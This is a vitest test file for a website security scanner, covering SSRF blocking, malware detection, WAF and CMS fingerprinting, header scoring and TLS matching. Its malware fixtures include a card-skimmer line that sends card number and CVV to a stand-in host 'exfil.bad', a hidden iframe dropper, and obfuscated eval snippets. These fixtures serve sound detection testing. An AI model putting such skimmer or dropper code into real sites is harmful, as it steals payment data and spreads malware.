import { describe, expect, it } from 'vitest';
import { auditSecurityHeaders, detectSoftwareAndCms, detectWafAndCdn } from '../src/worker/lib/audit';
import {
  analyzeContentForMalware,
  computeScriptObfuscationScore,
  extractExternalScripts,
  extractExternalScriptsWithMetadata,
  extractIframes,
  extractInternalPageLinks,
  extractMixedContent,
} from '../src/worker/lib/malware';
import { matchCertHostname } from '../src/worker/lib/tls';
import { extractRootDomain, isBlockedHostname, normalizeTargetUrl } from '../src/worker/lib/url';

describe('URL normalization & SSRF protection', () => {
  it('normalizes bare domains to https:// and extracts root domain', () => {
    const res = normalizeTargetUrl('blog.example.co.uk/test?a=1');
    expect(res.normalizedUrl).toBe('https://blog.example.co.uk/test?a=1');
    expect(res.hostname).toBe('blog.example.co.uk');
    expect(res.rootDomain).toBe('example.co.uk');
    expect(extractRootDomain('sitecheck.quraan.bd')).toBe('quraan.bd');
  });

  it('blocks private, loopback, and metadata addresses', () => {
    expect(isBlockedHostname('127.0.0.1')).toBe(true);
    expect(isBlockedHostname('169.254.169.254')).toBe(true);
    expect(isBlockedHostname('10.0.0.5')).toBe(true);
    expect(isBlockedHostname('192.168.1.1')).toBe(true);
    expect(isBlockedHostname('localhost')).toBe(true);
    expect(() => normalizeTargetUrl('http://127.0.0.1/admin')).toThrow();
    expect(() => normalizeTargetUrl('http://169.254.169.254/latest/meta-data')).toThrow();
    expect(() => normalizeTargetUrl('https://user:pass@example.com')).toThrow();
  });
});

describe('Malware & Threat Detection Engine', () => {
  it('detects obfuscated JS droppers, skimmers, hidden iframes, and cloaking', () => {
    const maliciousHtml = `
      <html>
        <body>
          <iframe src="https://evil-dropper.example/loader.html" style="display:none" width="0" height="0"></iframe>
          <script>
            eval(atob("YWxlcnQoMSk="));
            const s = String.fromCharCode(104,116,116,112,115,58,47,47,101,118,105,108,46,99,111,109);
          </script>
          <div style="display:none">buy cheap viagra online casino slot gacor</div>
        </body>
      </html>
    `;

    const iframes = extractIframes(maliciousHtml, 'https://victim.example/', 'victim.example');
    expect(iframes).toHaveLength(1);
    expect(iframes[0].hidden).toBe(true);
    expect(iframes[0].external).toBe(true);

    const findings = analyzeContentForMalware({
      html: maliciousHtml,
      finalUrl: 'https://victim.example/',
      hostname: 'victim.example',
      externalScripts: [
        {
          url: 'https://victim.example/assets/checkout.js',
          body: 'input.addEventListener("change", () => { fetch("https://exfil.bad/collect", { body: btoa(card_number + cvv) }); });',
        },
      ],
      iframes,
      cloakingDiverged: true,
      cloakingDetail: 'Googlebot redirected to spam.example',
    });

    const ruleIds = findings.map((f) => f.ruleId);
    expect(ruleIds).toContain('MAL-JS-ATOB-EXEC');
    expect(ruleIds).toContain('MAL-JS-CHARCODE-DROPPER');
    expect(ruleIds).toContain('MAL-SEO-SPAM-HIDDEN');
    expect(ruleIds).toContain('MAL-HIDDEN-EXTERNAL-IFRAME');
    expect(ruleIds).toContain('MAL-SKIMMER-MAGECART');
    expect(ruleIds).toContain('MAL-SEO-CLOAKING');
  });

  it('does not flag clean corporate footer text containing "owned by" or standard GTM noscript iframe', () => {
    const cleanHtml = `
      <html>
        <head>
          <title>Acme Corp</title>
          <link rel="alternate" type="application/rss+xml" href="http://acme.example/feed/" />
        </head>
        <body>
          <noscript><iframe src="https://www.googletagmanager.com/ns.html?id=GTM-P24PF4B" height="0" width="0" style="display:none;visibility:hidden"></iframe></noscript>
          <footer>This site is owned by Acme Corp.</footer>
        </body>
      </html>
    `;
    const iframes = extractIframes(cleanHtml, 'https://acme.example/', 'acme.example');
    const findings = analyzeContentForMalware({
      html: cleanHtml,
      finalUrl: 'https://acme.example/',
      hostname: 'acme.example',
      externalScripts: [],
      iframes,
      cloakingDiverged: false,
      cloakingDetail: 'Consistent',
    });
    expect(findings).toHaveLength(0);
    expect(extractMixedContent(cleanHtml, 'https://acme.example/')).toHaveLength(0);
  });

  it('extracts external scripts and detects mixed content on HTTPS pages', () => {
    const html = `
      <script src="/app.js"></script>
      <script src="http://cdn.insecure.example/widget.js"></script>
      <img src="http://img.insecure.example/logo.png" />
    `;
    const scripts = extractExternalScripts(html, 'https://secure.example/');
    expect(scripts).toEqual([
      'https://secure.example/app.js',
      'http://cdn.insecure.example/widget.js',
    ]);
    const mixed = extractMixedContent(html, 'https://secure.example/');
    expect(mixed).toHaveLength(2);
  });

  it('prioritizes high-risk internal pages, checks SRI metadata, and detects hex obfuscation', () => {
    const html = `
      <a href="/about">About</a>
      <a href="/checkout">Checkout</a>
      <a href="https://external.example/offsite">Offsite</a>
      <a href="/logo.png">Logo</a>
      <script src="https://cdn.example/a.js" integrity="sha384-abc"></script>
      <script src="https://cdn.example/b.js"></script>
    `;
    const links = extractInternalPageLinks(html, 'https://shop.example/', 'shop.example');
    expect(links[0]).toBe('https://shop.example/checkout');
    expect(links).toContain('https://shop.example/about');
    expect(links.some((l) => l.includes('external.example') || l.endsWith('.png'))).toBe(false);

    const refs = extractExternalScriptsWithMetadata(html, 'https://shop.example/');
    expect(refs[0].hasSri).toBe(true);
    expect(refs[1].hasSri).toBe(false);

    const hexPayload =
      'var _0x12ab=["\\x65\\x76\\x61\\x6c\\x28\\x31\\x29\\x3b\\x61\\x6c\\x65\\x72\\x74\\x28\\x31\\x29"]; eval(_0x12ab[0]);';
    expect(computeScriptObfuscationScore(hexPayload)).toBeGreaterThanOrEqual(30);
    const findings = analyzeContentForMalware({
      html: '',
      finalUrl: 'https://shop.example/',
      hostname: 'shop.example',
      externalScripts: [{ url: 'https://cdn.example/b.js', body: hexPayload }],
      iframes: [],
      cloakingDiverged: false,
      cloakingDetail: '',
    });
    expect(findings.some((f) => f.ruleId === 'MAL-JS-HEX-OBFUSCATION')).toBe(true);
  });
});

describe('WAF, Security Headers, TLS Wildcard & CMS Auditing', () => {
  it('detects Cloudflare and Sucuri WAF signatures', () => {
    const cfHeaders = new Headers({ 'cf-ray': '89abc-SIN', server: 'cloudflare' });
    const cfWaf = detectWafAndCdn(cfHeaders, [], '');
    expect(cfWaf.detected).toBe(true);
    expect(cfWaf.provider).toContain('Cloudflare');

    const sucuriHeaders = new Headers({ 'x-sucuri-id': '12004', server: 'Sucuri/Cloudproxy' });
    const sucuriWaf = detectWafAndCdn(sucuriHeaders, [], '');
    expect(sucuriWaf.detected).toBe(true);
    expect(sucuriWaf.provider).toContain('Sucuri');
  });

  it('scores security headers and detects information leaks', () => {
    const headers = new Headers({
      'strict-transport-security': 'max-age=31536000; includeSubDomains',
      'content-security-policy': "default-src 'self'",
      'x-frame-options': 'SAMEORIGIN',
      'x-content-type-options': 'nosniff',
      'referrer-policy': 'strict-origin-when-cross-origin',
      'permissions-policy': 'camera=()',
      'cross-origin-opener-policy': 'same-origin',
      'x-powered-by': 'PHP/8.1.2',
    });
    const audit = auditSecurityHeaders(headers, true);
    expect(audit.score).toBe(100);
    expect(audit.infoLeaks).toHaveLength(1);
    expect(audit.infoLeaks[0].header).toBe('X-Powered-By');
  });

  it('matches wildcard TLS SANs strictly to single subdomain depth', () => {
    expect(matchCertHostname('app.example.com', ['*.example.com'])).toBe(true);
    expect(matchCertHostname('deep.app.example.com', ['*.example.com'])).toBe(false);
    expect(matchCertHostname('example.com', ['*.example.com'])).toBe(false);
    expect(matchCertHostname('example.com', ['example.com', '*.example.com'])).toBe(true);
  });

  it('fingerprints WordPress plugins, themes, and outdated jQuery', async () => {
    const html = `
      <meta name="generator" content="WordPress 6.8" />
      <link rel="stylesheet" href="/wp-content/themes/astra/style.css?ver=4.6.0" />
      <script src="/wp-content/plugins/contact-form-7/includes/js/index.js?ver=5.9.8"></script>
      <script src="/js/jquery-3.3.1.min.js"></script>
    `;
    const sw = await detectSoftwareAndCms(html, new Headers());
    expect(sw.cms?.name).toBe('WordPress');
    expect(sw.wpPlugins[0]).toEqual({ slug: 'contact-form-7', version: '5.9.8' });
    expect(sw.wpThemes[0]).toEqual({ slug: 'astra', version: '4.6.0' });
    const jq = sw.technologies.find((t) => t.name === 'jQuery');
    expect(jq?.outdated).toBe(true);
  });
});
